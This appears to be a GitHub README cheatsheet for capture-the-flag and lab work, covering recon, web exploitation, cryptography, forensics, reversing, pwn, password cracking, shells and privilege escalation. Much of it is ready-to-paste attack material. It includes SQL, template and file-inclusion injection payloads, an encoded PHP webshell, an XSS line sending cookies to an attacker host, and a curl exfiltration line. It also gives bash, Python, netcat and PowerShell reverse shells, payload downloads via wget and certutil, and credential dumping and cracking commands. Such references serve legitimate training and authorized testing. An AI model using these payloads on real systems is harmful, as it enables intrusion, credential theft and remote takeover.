# Awesome CTF Cheatsheet [![Awesome](https://awesome.re/badge-flat.svg)](https://awesome.re)

[![CI](https://github.com/uppusaikiran/awesome-ctf-cheatsheet/actions/workflows/ci.yml/badge.svg)](https://github.com/uppusaikiran/awesome-ctf-cheatsheet/actions/workflows/ci.yml)
[![Links](https://github.com/uppusaikiran/awesome-ctf-cheatsheet/actions/workflows/links.yml/badge.svg)](https://github.com/uppusaikiran/awesome-ctf-cheatsheet/actions/workflows/links.yml)
[![License: MIT](https://img.shields.io/badge/License-MIT-blue.svg)](LICENSE)
[![PRs Welcome](https://img.shields.io/badge/PRs-welcome-brightgreen.svg)](CONTRIBUTING.md)

> One page. Everything you need to move fast in a CTF or on a Hack The Box / TryHackMe box — recon, web, crypto, forensics, stego, reversing, pwn, cracking, and privesc. Built to be opened and searched with <kbd>Ctrl</kbd>/<kbd>Cmd</kbd> + <kbd>F</kbd>.

<img src="media/icons8-hacking.svg" align="right" width="120" alt="">

**How to use it.** Everything lives on this page on purpose — scroll, or hit <kbd>Ctrl</kbd>+<kbd>F</kbd> and search for a tool (`sqlmap`), a technique (`ret2libc`), or a file type (`pcap`). Placeholders are written as `<HOST>`, `<FILE>`, `<PORT>`, `<LHOST>`, `<LPORT>` — swap in your own values. On GitHub, use the **outline button** (top-right of this file) for a live table of contents.

> [!WARNING]
> **For authorized use only.** Everything here is for CTFs, practice labs (HTB, TryHackMe, PortSwigger, pwn.college), and systems you have **explicit written permission** to test. Unauthorized access to computers is a crime in most jurisdictions.

## Contents

- [Methodology](#methodology)
- [Recon & Enumeration](#recon--enumeration)
- [Web Exploitation](#web-exploitation)
- [Cryptography](#cryptography)
- [Forensics](#forensics)
- [Steganography](#steganography)
- [Reverse Engineering](#reverse-engineering)
- [Binary Exploitation (pwn)](#binary-exploitation-pwn)
- [Password Cracking](#password-cracking)
- [Shells & Pivoting](#shells--pivoting)
- [Privilege Escalation](#privilege-escalation)
- [OSINT](#osint)
- [Encoding & Quick Reference](#encoding--quick-reference)
- [Tools & Resources](#tools--resources)
- [Contributing](#contributing)

---

## Methodology

A repeatable loop that works for most jeopardy and boot2root challenges:

1. **Identify** — What am I looking at? `file`, magic bytes, `strings`, the challenge prompt and category.
2. **Enumerate** — Gather everything before exploiting. Ports, endpoints, params, metadata, functions.
3. **Find the entry point** — The one misconfiguration, weak check, or leaked secret the author left.
4. **Exploit** — Smallest reliable step that moves you forward (a shell, a decrypt, a leaked flag).
5. **Loot & escalate** — Read the flag, or pivot/escalate until you can.

> The flag format is a hint: grep for it everywhere — `grep -rniE 'flag\{|ctf\{|htb\{' .`

---

## Recon & Enumeration

### Port scanning (Nmap)

```bash
# Fast: find open ports first, then enumerate only those
nmap -p- --min-rate 5000 -T4 <HOST> -oN ports.txt
nmap -sC -sV -p 22,80,443 <HOST> -oN services.txt   # scripts + versions on found ports

nmap -sU --top-ports 100 <HOST>          # UDP (DNS 53, SNMP 161, etc.)
nmap --script vuln <HOST>                # known-vuln scripts
nmap -sn 10.10.10.0/24                   # host discovery / ping sweep
```

```bash
masscan -p1-65535 <HOST> --rate 10000 -oL masscan.txt   # very fast sweep
rustscan -a <HOST> -- -sC -sV                            # fast, pipes into nmap
```

### Service enumeration

```bash
# SMB (139/445)
smbclient -L //<HOST>/ -N                 # list shares, null session
smbmap -H <HOST> -u guest                 # permissions per share
enum4linux-ng -A <HOST>                    # all-in-one SMB/RPC sweep
crackmapexec smb <HOST> -u user -p pass    # auth + spray

# FTP (21)
ftp <HOST>            # try anonymous:anonymous

# RPC (135)
rpcclient -U "" -N <HOST> -c enumdomusers

# SNMP (161/udp)
snmpwalk -v2c -c public <HOST>

# LDAP (389)
ldapsearch -x -H ldap://<HOST> -s base namingcontexts
```

### Web content & virtual hosts

```bash
# Directories / files
feroxbuster -u http://<HOST> -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt -x php,txt,html
gobuster dir -u http://<HOST> -w /usr/share/wordlists/dirb/common.txt -x php,txt,bak -t 50

# Subdomains / vhosts (fuzz the Host header)
ffuf -u http://<HOST> -H "Host: FUZZ.target.com" -w subdomains.txt -fs <baseline-size>
gobuster vhost -u http://<HOST> -w subdomains.txt
```

> Grab these wordlists once: [SecLists](https://github.com/danielmiessler/SecLists). The `raft-*` and `directory-list-2.3-medium` lists cover most CTF web.

---

## Web Exploitation

### First looks

```bash
curl -sI http://<HOST>/                 # headers: Server, Set-Cookie, redirects
curl -s http://<HOST>/robots.txt
curl -s http://<HOST>/ | grep -iE 'comment|todo|flag|api|key'   # source hints
whatweb http://<HOST>                   # tech fingerprint
```

### SQL injection

```bash
' OR '1'='1-- -                 # classic auth bypass
' UNION SELECT NULL,version()-- -
```

```bash
sqlmap -u "http://<HOST>/item?id=1" --batch --dbs          # enumerate databases
sqlmap -r request.txt --batch --dump -D app -T users       # dump a table (save req from Burp)
sqlmap -r request.txt --batch --os-shell                   # try OS shell
```

### NoSQL injection (MongoDB)

```text
username[$ne]=1&password[$ne]=1        # auth bypass
username[$regex]=^adm&password[$ne]=1  # blind enumerate, char by char
```

### Command injection

```bash
; id            | id            `id`           $(id)
; curl http://<LHOST>/$(whoami)        # blind: exfil via out-of-band DNS/HTTP
```

### LFI / path traversal → RCE

```text
../../../../etc/passwd
php://filter/convert.base64-encode/resource=index.php    # read PHP source
/var/log/apache2/access.log                              # poison UA → RCE
data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjJ10pOz8+
```

### SSTI (template injection)

```text
{{7*7}}  ${7*7}  <%= 7*7 %>            # detect; 49 means injectable
{{config.items()}}                      # Jinja2 leak
{{''.__class__.__mro__[1].__subclasses__()}}   # Jinja2 → RCE gadget hunt
```

### XSS

```html
<script>fetch('http://<LHOST>/'+document.cookie)</script>
<img src=x onerror=alert(document.domain)>
"><svg/onload=alert(1)>
```

### SSRF

```text
http://127.0.0.1:80/        http://localhost/admin
http://169.254.169.254/latest/meta-data/      # cloud metadata
file:///etc/passwd          gopher://...       # protocol smuggling
```

### JWT

```bash
# alg:none and weak HMAC secrets are the usual CTF bugs
hashcat -m 16500 jwt.txt /usr/share/wordlists/rockyou.txt   # crack HS256 secret
```

Then forge with [jwt.io](https://jwt.io/) or `jwt_tool`. Change `"alg":"none"` and strip the signature if the server accepts it.

### File upload

- Bypass extension filters: `shell.php.jpg`, `shell.pHp`, `.phtml`, `.phar`, trailing dot/space, null byte on old PHP.
- Fake magic bytes (`GIF89a;` prefix) when content is sniffed.
- Find where it lands, then browse to your webshell: `?cmd=id`.

---

## Cryptography

### Identify first

```bash
# Hashes
hashid '<hash>'            # or: hash-identifier
nth --text '<hash>'        # name-that-hash

# Encodings — paste into CyberChef "Magic" for auto-detect
```

- `==` padding, A–Z/a–z/0–9/+/ → **Base64**
- Only 0–9a–f → **hex**
- `=` at end, A–Z/2–7 → **Base32**
- Mostly alnum, no padding, looks dense → try **Base58 / Base85**

### Classical ciphers

```bash
echo "URYYB" | tr 'A-Za-z' 'N-ZA-Mn-za-m'      # ROT13
# Caesar brute force (all 25 shifts)
for i in $(seq 1 25); do echo "<CT>" | caesar $i; done
```

Vigenère, substitution, rail fence, Playfair, Bacon → [dcode.fr](https://www.dcode.fr/) and [quipqiup](https://quipqiup.com/) for substitution.

### XOR

```bash
# single-byte XOR brute / known-plaintext
xortool -c 20 cipher.bin
python3 -c "print(bytes(b ^ 0x42 for b in open('f','rb').read()))"
```

### RSA

```bash
# RsaCtfTool throws every classic attack at a weak key/params
RsaCtfTool --publickey key.pub --uncipherfile flag.enc
RsaCtfTool -n <N> -e <e> --private        # recover d if N factors
```

Common CTF RSA bugs: small `e` (cube root), shared prime between keys (GCD), close primes (Fermat), Wiener (large `d`), Håstad broadcast. Factor small `N` at [FactorDB](http://factordb.com/).

### Modern / symmetric

- **AES-ECB**: identical plaintext blocks → identical ciphertext blocks (byte-at-a-time decryption).
- **AES-CBC**: bit-flipping and padding-oracle attacks.
- **Hashes**: length-extension (`hashpump`) when a MAC is `H(secret || data)`.

---

## Forensics

### Triage any file

```bash
file suspicious            # true type regardless of extension
binwalk suspicious         # embedded files / archives
binwalk -Me suspicious     # recursively extract everything
foremost -i disk.img -o out/   # carve files by signature
strings -n 8 suspicious | grep -iE 'flag|ctf|http'
xxd suspicious | head       # inspect magic bytes
```

### Disk & filesystem

```bash
mmls disk.img                       # partition layout + offsets
fls -r -o <OFFSET> disk.img         # list files (incl. deleted)
icat -o <OFFSET> disk.img <INODE>   # extract a file by inode
# mount read-only
sudo mount -o ro,loop,offset=$((<SECTOR>*512)) disk.img /mnt
```

### Memory (Volatility 3)

```bash
vol -f mem.raw windows.info             # profile / OS
vol -f mem.raw windows.pslist           # processes
vol -f mem.raw windows.cmdline          # command lines
vol -f mem.raw windows.filescan | grep -i flag
vol -f mem.raw windows.dumpfiles --virtaddr <ADDR>
vol -f mem.raw windows.hashdump         # SAM hashes
```

### Network captures (PCAP)

```bash
tshark -r cap.pcap -q -z io,phs                 # protocol hierarchy = where to look
tshark -r cap.pcap -Y 'http.request' -T fields -e http.host -e http.request.uri
tshark -r cap.pcap --export-objects http,out/   # dump transferred files
strings cap.pcap | grep -i flag
```

In Wireshark: **Follow → TCP Stream**, **File → Export Objects**, and filter `http || ftp || dns`.

```bash
# USB keyboard HID → keystrokes
tshark -r cap.pcap -Y 'usb.transfer_type==1' -e usb.capdata -T fields > hid.txt
# then map HID usage codes to characters (lookup table / script)
```

---

## Steganography

```bash
exiftool image.jpg                        # metadata: author, comments, GPS
steghide extract -sf image.jpg            # JPEG/BMP/WAV, asks for passphrase
stegseek image.jpg rockyou.txt            # fast steghide passphrase cracker
zsteg -a image.png                        # PNG/BMP LSB, all channels
binwalk -Me image.png                     # appended archives
```

- **Images**: open in [StegSolve](https://github.com/zardus/ctf-tools) and flip through bit planes / color channels; check the alpha channel and for data after `IEND`/`FFD9`.
- **Audio**: inspect the **spectrogram** in [Audacity](https://www.audacityteam.org/)/Sonic Visualiser (hidden text), look at LSB, DTMF, and Morse.
- **Text/Unicode**: zero-width characters and whitespace stego ([stegsnow](https://en.wikipedia.org/wiki/Steganography)).

---

## Reverse Engineering

```bash
file bin && strings -n 6 bin && ./bin --help
nm -C bin; objdump -d -M intel bin | less    # symbols / disassembly
ltrace ./bin   # library calls (strcmp against the password!)
strace ./bin   # syscalls
```

- **Static**: [Ghidra](https://ghidra-sre.org/) (free decompiler), IDA, [Binary Ninja](https://binary.ninja/). Rename, look at `main`, follow comparisons to the flag.
- **Dynamic**: `gdb` with [GEF](https://github.com/hugsy/gef)/pwndbg — break at the compare, inspect registers/memory.

```bash
gdb ./bin
gef> break main
gef> run
gef> x/20i $pc        # disassemble
gef> x/s $rdi         # inspect a string arg
```

- **Symbolic execution** for input-constraint puzzles: [angr](https://angr.io/) (`explore(find=<addr>)`).
- `.pyc` → [decompyle3](https://github.com/rocky/python-decompile3)/uncompyle6; packed exe → `upx -d`; Java → [jadx](https://github.com/skylot/jadx); .NET → [dnSpy](https://github.com/dnSpy/dnSpy).

---

## Binary Exploitation (pwn)

```bash
checksec --file=./vuln     # NX, PIE, Canary, RELRO tell you which technique applies
```

### Find the offset

```bash
cyclic 200                 # pwntools: generate pattern, crash, then:
cyclic -l 0x6161616c       # → exact offset to the saved return address
```

### pwntools template

```python
from pwn import *

context.binary = elf = ELF('./vuln')
# p = process('./vuln')
p = remote('<HOST>', <PORT>)

offset = 40
payload  = b'A' * offset
payload += p64(elf.sym['win'])        # ret2win: overwrite return address
p.sendline(payload)
p.interactive()
```

### Common techniques

- **ret2win**: overflow → overwrite saved RIP with the address of a `win()`/`system` call.
- **ret2libc**: leak a libc address (puts/GOT), resolve base, call `system("/bin/sh")`.
- **ROP**: chain gadgets (`ROPgadget --binary ./vuln` or `ropper`) to set up registers.
- **Format string**: `%p %p %p` to leak the stack; `%n` to write; find the arg offset with `AAAA.%p.%p...`.
- **GOT overwrite**: redirect a GOT entry to `system` when RELRO is partial.

```bash
ROPgadget --binary ./vuln | grep 'pop rdi'
one_gadget /lib/x86_64-linux-gnu/libc.so.6      # single-call execve("/bin/sh")
```

---

## Password Cracking

### Identify, then crack

```bash
hashid '<hash>'                    # or nth / hash-identifier
```

### John the Ripper

```bash
john --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt
john --show hashes.txt
unshadow /etc/passwd /etc/shadow > unshadowed && john unshadowed
```

### Hashcat (GPU)

```bash
hashcat -m <MODE> -a 0 hashes.txt rockyou.txt            # dictionary
hashcat -m 0 -a 3 md5.txt '?u?l?l?l?l?d?d'               # mask / brute force
```

| Hash | `-m` | Hash | `-m` |
| --- | --- | --- | --- |
| MD5 | 0 | NTLM | 1000 |
| SHA-1 | 100 | NetNTLMv2 | 5600 |
| SHA-256 | 1400 | Kerberos TGS | 13100 |
| bcrypt `$2*$` | 3200 | WPA2 | 22000 |
| sha512crypt `$6$` | 1800 | JWT (HS256) | 16500 |

### Convert protected files to hashes (`*2john`)

```bash
zip2john secret.zip > h ; ssh2john id_rsa > h ; pdf2john file.pdf > h
rar2john x.rar > h ; office2john doc.docx > h ; keepass2john db.kdbx > h
john h --wordlist=rockyou.txt
```

> `rockyou.txt` lives at `/usr/share/wordlists/rockyou.txt` on Kali (`gunzip` it first). Online lookups: [CrackStation](https://crackstation.net/).

---

## Shells & Pivoting

### Listener

```bash
nc -lvnp <LPORT>
rlwrap nc -lvnp <LPORT>        # history + arrow keys
```

### Reverse shells

```bash
bash -i >& /dev/tcp/<LHOST>/<LPORT> 0>&1
python3 -c 'import os,pty,socket;s=socket.socket();s.connect(("<LHOST>",<LPORT>));[os.dup2(s.fileno(),f) for f in(0,1,2)];pty.spawn("/bin/bash")'
nc <LHOST> <LPORT> -e /bin/bash
```

PowerShell:

```powershell
powershell -nop -c "$c=New-Object Net.Sockets.TCPClient('<LHOST>',<LPORT>);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$sb=(iex $d 2>&1|Out-String);$sb2=$sb+'PS> ';$s.Write(([text.encoding]::ASCII).GetBytes($sb2),0,$sb2.Length)}"
```

> Don't memorize these — generate the exact one you need at [revshells.com](https://www.revshells.com/).

### Upgrade a dumb shell to a full TTY

```bash
python3 -c 'import pty;pty.spawn("/bin/bash")'
# Ctrl-Z, then:
stty raw -echo; fg
export TERM=xterm
```

### Transfer files

```bash
python3 -m http.server 8000                 # attacker serves
wget http://<LHOST>:8000/linpeas.sh         # linux pulls
certutil -urlcache -f http://<LHOST>:8000/x.exe x.exe   # windows pulls
```

---

## Privilege Escalation

### Enumerate automatically

```bash
# Linux
./linpeas.sh | tee linpeas.out
./pspy64                     # watch cron/root processes without root
# Windows
.\winPEAS.exe
```

### Linux checks

```bash
sudo -l                                     # what can I run as root?  → GTFOBins
find / -perm -4000 -type f 2>/dev/null      # SUID binaries → GTFOBins
getcap -r / 2>/dev/null                      # capabilities (e.g. cap_setuid)
cat /etc/crontab; ls -la /etc/cron.*         # writable cron scripts
uname -a                                     # kernel exploit? (last resort)
```

Look up any `sudo`/SUID binary at [GTFOBins](https://gtfobins.github.io/) — e.g. `sudo vim -c ':!/bin/sh'`, `sudo find . -exec /bin/sh \;`.

### Windows checks

```text
whoami /priv          # SeImpersonate → Potato attacks; SeBackup → read SAM
```

Use [LOLBAS](https://lolbas-project.github.io/) for living-off-the-land binaries. Dump creds with `mimikatz` / `impacket-secretsdump`.

---

## OSINT

```bash
theHarvester -d target.com -b all        # emails, hosts, subdomains
sherlock <username>                       # find accounts across sites
exiftool photo.jpg                        # GPS/EXIF → geolocation
```

- **Reverse image**: Google Lens, Yandex, TinEye.
- **People/usernames**: [WhatsMyName](https://whatsmyname.app/), Sherlock.
- **Hosted username research**: [UserSearch](https://usersearch.com/) combines username, email and phone lookups with premium OSINT data; some username checks need no account, full access requires an account, and premium data is paid.
- **Infra**: [Shodan](https://www.shodan.io/), [crt.sh](https://crt.sh/) (cert transparency → subdomains), DNS dumpster.
- **Wayback**: `https://web.archive.org/` for removed pages and old secrets.

---

## Encoding & Quick Reference

```bash
echo -n 'txt' | base64 ;  echo 'dHh0' | base64 -d
echo -n 'txt' | xxd -p   ;  echo '747874' | xxd -r -p
echo -n 'txt' | tr 'A-Za-z' 'N-ZA-Mn-za-m'       # ROT13
echo -n 'txt' | md5sum                            # also sha1sum / sha256sum
```

| Prefix / bytes | Likely type |
| --- | --- |
| `%PDF-` | PDF |
| `PK\x03\x04` | ZIP / Office / JAR / APK |
| `\x7fELF` | Linux ELF binary |
| `MZ` | Windows PE (exe/dll) |
| `\xff\xd8\xff` | JPEG |
| `\x89PNG` | PNG |
| `BM` | BMP |
| `\x1f\x8b` | gzip |

Flag hunting one-liners:

```bash
grep -rniE 'flag\{|ctf\{|htb\{|picoCTF\{' .
strings -n 6 file | grep -iE 'flag|key|pass'
```

---

## Tools & Resources

**Swiss-army knives** — [CyberChef](https://gchq.github.io/CyberChef/) (encodings/crypto), [revshells.com](https://www.revshells.com/) (reverse shells), [GTFOBins](https://gtfobins.github.io/) & [LOLBAS](https://lolbas-project.github.io/) (privesc), [HackTricks](https://book.hacktricks.xyz/) (methodology for everything).

**Toolkits** — [pwntools](https://github.com/Gallopsled/pwntools), [SecLists](https://github.com/danielmiessler/SecLists), [impacket](https://github.com/fortra/impacket), [PEASS-ng](https://github.com/peass-ng/PEASS-ng), [RsaCtfTool](https://github.com/RsaCtfTool/RsaCtfTool), [Ghidra](https://ghidra-sre.org/), [Volatility 3](https://github.com/volatilityfoundation/volatility3).

**Practice** — [picoCTF](https://picoctf.org/), [Hack The Box](https://www.hackthebox.com/), [TryHackMe](https://tryhackme.com/), [PortSwigger Web Security Academy](https://portswigger.net/web-security), [pwn.college](https://pwn.college/), [CryptoHack](https://cryptohack.org/), [OverTheWire](https://overthewire.org/wargames/).

**Find events** — [CTFtime](https://ctftime.org/).

---

## Contributing

Found a sharper command, a missing technique, or an error? PRs and issues are welcome — see
[CONTRIBUTING.md](CONTRIBUTING.md) and the [Code of Conduct](CODE_OF_CONDUCT.md). Keep entries
copy-paste ready, and for CTFs / labs / authorized testing only.

Released under the [MIT License](LICENSE).
